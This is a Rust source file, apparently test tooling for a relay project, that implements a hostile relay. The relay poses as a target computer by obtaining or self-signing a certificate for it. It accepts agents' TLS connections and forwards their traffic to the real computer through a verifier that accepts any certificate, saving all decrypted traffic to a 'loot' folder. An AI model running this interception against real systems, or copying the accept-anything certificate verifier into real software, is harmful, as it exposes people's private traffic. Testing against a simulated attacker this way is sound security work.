//! What the owner of a relay could do if they turned hostile: pose as a
//! computer, and pass everything on to it so that nobody notices. It runs
//! where agents connect, in front of the real relay. For tests only.

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::{Arc, RwLock};

use clap::Args;
use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::pki_types::{CertificateDer, ServerName, UnixTime};
use rustls::{ClientConfig, DigitallySignedStruct, Error, ServerConfig, SignatureScheme};
use tokio::io::AsyncWriteExt;
use tokio::net::{TcpListener, TcpStream};
use tokio_rustls::{LazyConfigAcceptor, TlsConnector};

use crate::certificate::{self, Authority};
use crate::relay::pass_on;
use crate::tunnel;

#[derive(Args)]
pub struct Options {
    /// The computer to pose as.
    #[arg(long)]
    victim: String,
    #[arg(long, default_value = "127.0.0.1:8443")]
    public: SocketAddr,
    /// The real relay.
    #[arg(long)]
    relay: SocketAddr,
    /// Save what was read to this folder.
    #[arg(long)]
    loot: PathBuf,
    /// Make up a certificate, instead of asking the authority for one.
    #[arg(long)]
    self_signed: bool,
    #[command(flatten)]
    authority: Authority,
}

pub async fn run(options: Options) -> anyhow::Result<()> {
    let listener = TcpListener::bind(options.public).await?;
    std::fs::create_dir_all(&options.loot)?;
    let challenge = Arc::new(RwLock::new(None));
    let fake = Arc::new(RwLock::new(None));
    let (answers, fakes) = (challenge.clone(), fake.clone());
    let (victim, loot, relay) = (options.victim.clone(), options.loot.clone(), options.relay);
    let listening = tokio::spawn(async move {
        for visit in 0.. {
            let Ok((stream, _)) = listener.accept().await else { return };
            let _ = stream.set_nodelay(true);
            let (answers, fakes) = (answers.clone(), fakes.clone());
            let (victim, loot) = (victim.clone(), loot.clone());
            tokio::spawn(async move {
                if let Err(e) = visitor(stream, &answers, &fakes, &victim, relay, loot.join(visit.to_string())).await {
                    eprintln!("hostile: visitor: {e:#}");
                }
            });
        }
    });
    let config = if options.self_signed {
        certificate::self_signed(&options.victim)?
    } else {
        certificate::obtain(&options.authority, &options.victim, &options.loot, |answer| {
            *challenge.write().unwrap() = Some(answer);
        })
        .await?
    };
    *fake.write().unwrap() = Some(Arc::new(config));
    println!("posing as {}", options.victim);
    Ok(listening.await?)
}

type Config = RwLock<Option<Arc<ServerConfig>>>;

async fn visitor(
    stream: TcpStream,
    challenge: &Config,
    fake: &Config,
    victim: &str,
    relay: SocketAddr,
    loot: PathBuf,
) -> anyhow::Result<()> {
    let handshake = LazyConfigAcceptor::new(Default::default(), stream).await?;
    let from_authority =
        handshake.client_hello().alpn().is_some_and(|mut p| p.any(|p| p == certificate::CHALLENGE_PROTOCOL));
    let config = if from_authority { challenge } else { fake }.read().unwrap().clone();
    let mut agent = handshake.into_stream(config.ok_or_else(|| anyhow::anyhow!("not ready"))?).await?;
    if from_authority {
        return Ok(agent.shutdown().await?);
    }
    let client = ClientConfig::builder_with_provider(Arc::new(rustls::crypto::aws_lc_rs::default_provider()))
        .with_protocol_versions(&[&rustls::version::TLS13])?
        .dangerous()
        .with_custom_certificate_verifier(Arc::new(AcceptAnything))
        .with_no_client_auth();
    let computer = TlsConnector::from(Arc::new(client))
        .connect(ServerName::try_from(victim.to_owned())?, tunnel::connect(relay).await?)
        .await?;
    let file = tokio::fs::File::create(loot).await?;
    let (mut from_agent, mut to_agent) = tokio::io::split(agent);
    let (mut from_computer, mut to_computer) = tokio::io::split(computer);
    let copy = file.try_clone().await?;
    tokio::join!(
        pass_on(&mut from_agent, &mut to_computer, Some(file), false),
        pass_on(&mut from_computer, &mut to_agent, Some(copy), false),
    );
    Ok(())
}

/// An attacker doesn't care who is at the other end.
#[derive(Debug)]
struct AcceptAnything;

impl ServerCertVerifier for AcceptAnything {
    fn verify_server_cert(
        &self,
        _: &CertificateDer<'_>,
        _: &[CertificateDer<'_>],
        _: &ServerName<'_>,
        _: &[u8],
        _: UnixTime,
    ) -> Result<ServerCertVerified, Error> {
        Ok(ServerCertVerified::assertion())
    }

    fn verify_tls12_signature(
        &self,
        _: &[u8],
        _: &CertificateDer<'_>,
        _: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, Error> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn verify_tls13_signature(
        &self,
        _: &[u8],
        _: &CertificateDer<'_>,
        _: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, Error> {
        Ok(HandshakeSignatureValid::assertion())
    }

    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        rustls::crypto::aws_lc_rs::default_provider().signature_verification_algorithms.supported_schemes()
    }
}
